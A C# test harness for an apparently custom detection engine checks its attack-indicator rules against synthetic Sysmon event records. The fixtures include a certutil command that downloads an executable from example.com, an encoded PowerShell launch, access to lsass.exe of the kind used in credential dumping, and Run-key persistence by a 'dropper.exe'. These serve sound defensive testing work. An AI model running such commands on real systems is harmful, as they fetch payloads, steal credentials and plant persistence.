using System.Security;
using Aegis.Core.Ioa;
using Aegis.Ioa;

var passed = 0;
var failed = 0;

void Check(string name, bool ok)
{
    if (ok)
    {
        passed++;
        Console.WriteLine($"PASS {name}");
    }
    else
    {
        failed++;
        Console.WriteLine($"FAIL {name}");
    }
}

static string Xml(int eventId, params (string Name, string Value)[] data)
{
    var sb = new System.Text.StringBuilder();
    sb.Append("<Event xmlns=\"http://schemas.microsoft.com/win/2004/08/events/event\"><System>");
    sb.Append("<Provider Name=\"Microsoft-Windows-Sysmon\"/>");
    sb.Append($"<EventID>{eventId}</EventID>");
    sb.Append("<TimeCreated SystemTime=\"2027-01-01T05:00:00.0000000Z\"/>");
    sb.Append("</System><EventData>");
    foreach (var (name, value) in data)
    {
        sb.Append($"<Data Name=\"{name}\">{SecurityElement.Escape(value)}</Data>");
    }

    sb.Append("</EventData></Event>");
    return sb.ToString();
}

static IReadOnlyList<IoaHit> Eval(IoaEngine engine, string xml)
{
    return SysmonEventParser.TryParse(xml, out var evt) && evt is not null
        ? engine.Evaluate(evt)
        : Array.Empty<IoaHit>();
}

static bool HasHit(IReadOnlyList<IoaHit> hits, string ruleId) =>
    hits.Any(hit => hit.Rule.Id == ruleId);

// ---------- seed rules parse ----------
var rulesPath = args.Length > 0 ? args[0] : Path.Combine("data", "seed", "ioa", "rules.json");
var seedJson = File.ReadAllText(rulesPath);
var seedRules = IoaRuleSet.Parse(seedJson, "seed");
Check($"seed rules parse ({seedRules.RuleCount} rules)", seedRules.RuleCount >= 30);
Check("seed rules revision is stable", seedRules.Revision.Length == 16);

var engine = new IoaEngine();
engine.UpdateRules(seedRules);
Check("engine rule count", engine.RuleCount == seedRules.RuleCount);

// ---------- EID 1: encoded PowerShell ----------
var psGuid = "{AAAA0001-0000-0000-0000-000000000001}";
var psEncoded = Xml(1,
    ("UtcTime", "2027-01-01 05:00:00.000"),
    ("ProcessGuid", psGuid),
    ("ProcessId", "4321"),
    ("Image", @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"),
    ("CommandLine", "powershell.exe -NoProfile -EncodedCommand VwByAGkAdABlAC0ATwB1AHQAcAB1AHQAIABvAGsA"),
    ("ParentImage", @"C:\Windows\explorer.exe"));
var encodedHits = Eval(engine, psEncoded);
Check("EID1 encoded PowerShell -> ps-encoded-command", HasHit(encodedHits, "ps-encoded-command"));
Check("EID1 encoded PowerShell severity High", encodedHits.Any(h => h.Rule.Id == "ps-encoded-command" && h.Rule.Severity == Aegis.Core.Models.ThreatSeverity.High));

var psFile = Xml(1,
    ("UtcTime", "2027-01-01 05:00:01.000"),
    ("ProcessGuid", "{AAAA0002-0000-0000-0000-000000000002}"),
    ("ProcessId", "4322"),
    ("Image", @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"),
    ("CommandLine", @"powershell.exe -NoProfile -File C:\scripts\test.ps1"),
    ("ParentImage", @"C:\Windows\explorer.exe"));
Check("EID1 powershell -File -> no hit", Eval(engine, psFile).Count == 0);

// same ProcessGuid within cooldown -> suppressed
var psEncodedAgain = Xml(1,
    ("UtcTime", "2027-01-01 05:00:10.000"),
    ("ProcessGuid", psGuid),
    ("ProcessId", "4321"),
    ("Image", @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"),
    ("CommandLine", "powershell.exe -enc VwByAGkAdABlAC0ATwB1AHQAcAB1AHQAIABvAGsA"),
    ("ParentImage", @"C:\Windows\explorer.exe"));
Check("cooldown suppresses repeat hit (same process)", !HasHit(Eval(engine, psEncodedAgain), "ps-encoded-command"));

// ---------- EID 1: certutil ----------
var certutil = Xml(1,
    ("UtcTime", "2027-01-01 05:01:00.000"),
    ("ProcessGuid", "{CCCC0001-0000-0000-0000-000000000001}"),
    ("ProcessId", "4400"),
    ("Image", @"C:\Windows\System32\certutil.exe"),
    ("CommandLine", @"certutil.exe -urlcache -split -f https://example.com/a.exe a.exe"),
    ("ParentImage", @"C:\Windows\System32\cmd.exe"));
Check("EID1 certutil download -> certutil-download", HasHit(Eval(engine, certutil), "certutil-download"));

// ---------- EID 10: lsass access ----------
var lsass = Xml(10,
    ("UtcTime", "2027-01-01 05:02:00.000"),
    ("SourceProcessGUID", "{DDDD0001-0000-0000-0000-000000000001}"),
    ("SourceProcessId", "1234"),
    ("SourceImage", @"C:\Users\test\AppData\Local\Temp\notepad.exe"),
    ("TargetProcessGUID", "{DDDD0002-0000-0000-0000-000000000002}"),
    ("TargetProcessId", "640"),
    ("TargetImage", @"C:\Windows\System32\lsass.exe"),
    ("GrantedAccess", "0x1010"));
var lsassHits = Eval(engine, lsass);
Check("EID10 lsass access -> lsass-access (Critical)", HasHit(lsassHits, "lsass-access"));
Check("EID10 lsass hit is Critical", lsassHits.Any(h => h.Rule.Id == "lsass-access" && h.Rule.Severity == Aegis.Core.Models.ThreatSeverity.Critical));

var lsassDefender = Xml(10,
    ("UtcTime", "2027-01-01 05:02:05.000"),
    ("SourceProcessGUID", "{DDDD0003-0000-0000-0000-000000000003}"),
    ("SourceProcessId", "2222"),
    ("SourceImage", @"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18\MsMpEng.exe"),
    ("TargetProcessGUID", "{DDDD0002-0000-0000-0000-000000000002}"),
    ("TargetProcessId", "640"),
    ("TargetImage", @"C:\Windows\System32\lsass.exe"),
    ("GrantedAccess", "0x1010"));
Check("EID10 lsass access from MsMpEng excluded", !HasHit(Eval(engine, lsassDefender), "lsass-access"));

// ---------- threshold: custom rule set ----------
var thresholdRules = IoaRuleSet.Parse("""
{
  "schemaVersion": 1,
  "rules": [
    {
      "id": "test-threshold",
      "name": "threshold test",
      "severity": "Medium",
      "event": 13,
      "match": { "targetObject": "\\\\currentversion\\\\run(once)?\\\\" },
      "threshold": { "minMatches": 2, "windowSeconds": 60, "keyField": "processGuid" }
    }
  ]
}
""", "threshold-test");
Check("threshold rules parse", thresholdRules.RuleCount == 1);
var tEngine = new IoaEngine();
tEngine.UpdateRules(thresholdRules);

string RegXml(string guid, string time) => Xml(13,
    ("UtcTime", time),
    ("ProcessGuid", guid),
    ("ProcessId", "777"),
    ("Image", @"C:\Users\test\AppData\Local\Temp\dropper.exe"),
    ("EventType", "SetValue"),
    ("TargetObject", @"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\TestValue"),
    ("Details", "C:\\test\\x.exe"));

const string tGuid = "{EEEE0001-0000-0000-0000-000000000001}";
Check("threshold first match no hit", Eval(tEngine, RegXml(tGuid, "2027-01-01 06:00:00.000")).Count == 0);
Check("threshold second match hit", HasHit(Eval(tEngine, RegXml(tGuid, "2027-01-01 06:00:10.000")), "test-threshold"));
// different process guid
const string tGuid2 = "{EEEE0002-0000-0000-0000-000000000002}";
Check("threshold other process no hit", Eval(tEngine, RegXml(tGuid2, "2027-01-01 06:00:20.000")).Count == 0);
// window expiry: two matches 65s apart -> no hit
const string tGuid3 = "{EEEE0003-0000-0000-0000-000000000003}";
Check("threshold first (windowed) no hit", Eval(tEngine, RegXml(tGuid3, "2027-01-01 06:01:00.000")).Count == 0);
Check("threshold outside window no hit", Eval(tEngine, RegXml(tGuid3, "2027-01-01 06:02:05.000")).Count == 0);

// ---------- sequence: Office spawns script host ----------
const string officeGuid = "{FFFF0001-0000-0000-0000-000000000001}";
var officeEvent = Xml(1,
    ("UtcTime", "2027-01-01 07:00:00.000"),
    ("ProcessGuid", officeGuid),
    ("ProcessId", "9001"),
    ("Image", @"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"),
    ("CommandLine", "\"WINWORD.EXE\" /n doc.docx"),
    ("ParentImage", @"C:\Windows\explorer.exe"));
Check("office event alone no sequence hit", !HasHit(Eval(engine, officeEvent), "office-spawns-script"));

var officeChild = Xml(1,
    ("UtcTime", "2027-01-01 07:00:30.000"),
    ("ProcessGuid", "{FFFF0002-0000-0000-0000-000000000002}"),
    ("ParentProcessGuid", officeGuid),
    ("ProcessId", "9100"),
    ("Image", @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"),
    ("CommandLine", @"powershell.exe -NoProfile -File C:\scripts\a.ps1"),
    ("ParentImage", @"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"));
Check("office child within window -> office-spawns-script", HasHit(Eval(engine, officeChild), "office-spawns-script"));

const string officeGuid2 = "{FFFF0003-0000-0000-0000-000000000003}";
var officeLate = Xml(1,
    ("UtcTime", "2027-01-01 08:00:00.000"),
    ("ProcessGuid", officeGuid2),
    ("ProcessId", "9003"),
    ("Image", @"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"),
    ("CommandLine", "\"WINWORD.EXE\" /n doc2.docx"),
    ("ParentImage", @"C:\Windows\explorer.exe"));
Eval(engine, officeLate);
var officeLateChild = Xml(1,
    ("UtcTime", "2027-01-01 08:02:30.000"),
    ("ProcessGuid", "{FFFF0004-0000-0000-0000-000000000004}"),
    ("ParentProcessGuid", officeGuid2),
    ("ProcessId", "9103"),
    ("Image", @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"),
    ("CommandLine", @"powershell.exe -NoProfile -File C:\scripts\b.ps1"),
    ("ParentImage", @"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"));
Check("office child outside window no hit", !HasHit(Eval(engine, officeLateChild), "office-spawns-script"));

// ---------- parser robustness ----------
Check("malformed XML rejected", !SysmonEventParser.TryParse("<Event>broken", out _));
Check("empty XML rejected", !SysmonEventParser.TryParse("", out _));
Check("unknown event id rejected", !SysmonEventParser.TryParse(Xml(99, ("UtcTime", "2027-01-01 05:00:00.000")), out _));

// parser maps EID 10 SourceProcessGUID (uppercase GUID) to processGuid
var parsedOk = SysmonEventParser.TryParse(lsass, out var lsassEvent);
Check("EID10 parse ok", parsedOk && lsassEvent is not null);
Check("EID10 processGuid mapped", lsassEvent is not null && lsassEvent.ProcessGuid == "{DDDD0001-0000-0000-0000-000000000001}");
Check("EID10 processId parsed", lsassEvent is not null && lsassEvent.ProcessId == 1234);

// ---------- rule validation errors ----------
bool Throws(Action action)
{
    try
    {
        action();
        return false;
    }
    catch (IoaRuleParseException)
    {
        return true;
    }
}

Check("unknown matcher field rejected", Throws(() => IoaRuleSet.Parse(
    """{"rules":[{"id":"x","name":"x","severity":"High","event":1,"match":{"bogusField":"a"}}]}""", "t")));
Check("bad regex rejected", Throws(() => IoaRuleSet.Parse(
    """{"rules":[{"id":"x","name":"x","severity":"High","event":1,"match":{"image":"("}}]}""", "t")));
Check("duplicate id rejected", Throws(() => IoaRuleSet.Parse(
    """{"rules":[{"id":"x","name":"x","severity":"High","event":1,"match":{"image":"a"}},{"id":"x","name":"y","severity":"High","event":1,"match":{"image":"b"}}]}""", "t")));
Check("missing severity rejected", Throws(() => IoaRuleSet.Parse(
    """{"rules":[{"id":"x","name":"x","event":1,"match":{"image":"a"}}]}""", "t")));
Check("unknown rule property rejected", Throws(() => IoaRuleSet.Parse(
    """{"rules":[{"id":"x","name":"x","severity":"High","event":1,"match":{"image":"a"},"extra":1}]}""", "t")));
Check("empty rule set parses to zero", IoaRuleSet.Parse("""{"rules":[]}""", "t").RuleCount == 0);
Check("IoaRuleSet.Empty has no rules", IoaRuleSet.Empty.RuleCount == 0);

Console.WriteLine($"\n{passed} passed, {failed} failed");
return failed == 0 ? 0 : 1;
